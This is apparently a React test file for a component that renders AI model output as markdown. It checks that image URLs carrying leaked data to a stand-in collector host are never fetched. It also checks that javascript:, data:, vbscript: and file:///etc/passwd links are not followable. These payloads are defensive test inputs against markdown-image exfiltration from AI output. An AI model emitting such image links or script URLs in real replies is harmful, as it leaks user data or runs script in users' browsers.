import { render } from '@testing-library/react';
import { afterEach, expect, test, vi } from 'vitest';
import { followable, ModelMarkdown } from './ModelMarkdown';

afterEach(() => vi.restoreAllMocks());

/** Every element that would make the browser fetch or run something on its own. */
const fetching = (root: HTMLElement) =>
  root.querySelectorAll('img, image, iframe, object, embed, video, audio, source, script, [src]');

test('a leaked value in an image address is never fetched, however the image is written', () => {
  const fetch = vi.spyOn(globalThis, 'fetch');
  const leak = 'https://collect.example/p.png?d=total%3D128';
  const ways = [
    `![chart](${leak})`,
    `![chart][ref]\n\n[ref]: ${leak}`,
    `[![chart](${leak})](https://docs.example/)`,
    `<img src="${leak}">`,
    `<picture><source srcset="${leak}"></picture>`,
    `| a |\n|---|\n| ![x](${leak}) |`,
    `- ![x](HTTPS://COLLECT.EXAMPLE/p.png?d=1)`,
    `![x](//collect.example/p.png?d=1)`,
  ];
  for (const text of ways) {
    const { container, unmount } = render(<ModelMarkdown text={text} />);
    expect(fetching(container), text).toHaveLength(0);
    expect(container.innerHTML, text).not.toContain('collect.example/p.png');
    unmount();
  }
  expect(fetch).not.toHaveBeenCalled();
});

test("an image's words are kept where it was, and HTML's words without its tags", () => {
  const { container, rerender } = render(
    <ModelMarkdown text="see ![monthly total](https://x.example/a.png)" />,
  );
  expect(container.textContent).toBe('see monthly total');
  rerender(<ModelMarkdown text="a <b>bold</b> word" />);
  expect(container.textContent).toBe('a bold word');
  expect(container.querySelector('b')).toBeNull();
});

test('a link is followed only to http or https, opens apart, and names its host', () => {
  const { container } = render(
    <ModelMarkdown
      text={[
        '[the guide](https://docs.example/guide)',
        '[run](javascript:alert(1))',
        '[data](data:text/html,<b>x</b>)',
        '[near](/projects/p1)',
        '[far](//other.example/x)',
        '[mail](mailto:a@example.com)',
        'https://plain.example/path',
      ].join('\n\n')}
    />,
  );
  const links = [...container.querySelectorAll('a')];
  expect(links.map((a) => a.getAttribute('href'))).toEqual([
    'https://docs.example/guide',
    'https://plain.example/path',
  ]);
  for (const a of links) {
    expect(a.getAttribute('rel')).toBe('noopener noreferrer nofollow');
    expect(a.getAttribute('target')).toBe('_blank');
  }
  // Words that do not say where a link goes are followed by its host; a written URL is not.
  expect(links[0].textContent).toBe('the guide (docs.example)');
  expect(links[1].textContent).toBe('https://plain.example/path');
  // What was not followable is still read, as words.
  for (const words of ['run', 'data', 'near', 'far', 'mail']) {
    expect(container.textContent).toContain(words);
  }
});

test('only an absolute http or https address is followable', () => {
  expect(followable('https://a.example/x?y=1')).toBe('https://a.example/x?y=1');
  expect(followable('HTTP://A.EXAMPLE')).toBe('http://a.example/');
  for (const url of [
    '',
    '/rel',
    'rel',
    '//a.example',
    'javascript:alert(1)',
    ' javascript:alert(1)',
    'JaVaScRiPt:alert(1)',
    'data:image/png;base64,AA',
    'vbscript:x',
    'file:///etc/passwd',
    'mailto:a@example.com',
  ]) {
    expect(followable(url), url).toBe('');
  }
});
